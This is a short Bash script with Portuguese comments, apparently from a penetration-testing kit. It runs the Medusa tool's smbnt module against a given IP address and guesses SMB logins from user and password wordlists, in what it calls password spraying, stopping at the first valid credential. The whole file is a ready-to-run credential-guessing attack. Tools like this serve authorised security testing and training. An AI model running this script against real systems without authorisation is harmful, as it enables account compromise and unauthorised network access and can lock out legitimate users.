#!/bin/bash
# medusa_smb.sh
# Uso: medusa_smb.sh <TARGET_IP>
if [ "$#" -ne 1 ]; then
  echo "Uso: $0 <TARGET_IP>"
  exit 1
fi
TARGET=$1
WL_USERS="../wordlists/users.txt"
WL_PASS="../wordlists/passwords.txt"

echo "[*] Iniciando password spraying SMB com Medusa contra ${TARGET}"
echo "[*] Usuários: ${WL_USERS} | Senhas: ${WL_PASS}"
# Módulo smbnt (quando disponível). Ajuste conforme a versão do medusa instalado.
medusa -h ${TARGET} -U ${WL_USERS} -P ${WL_PASS} -M smbnt -t 6 -f
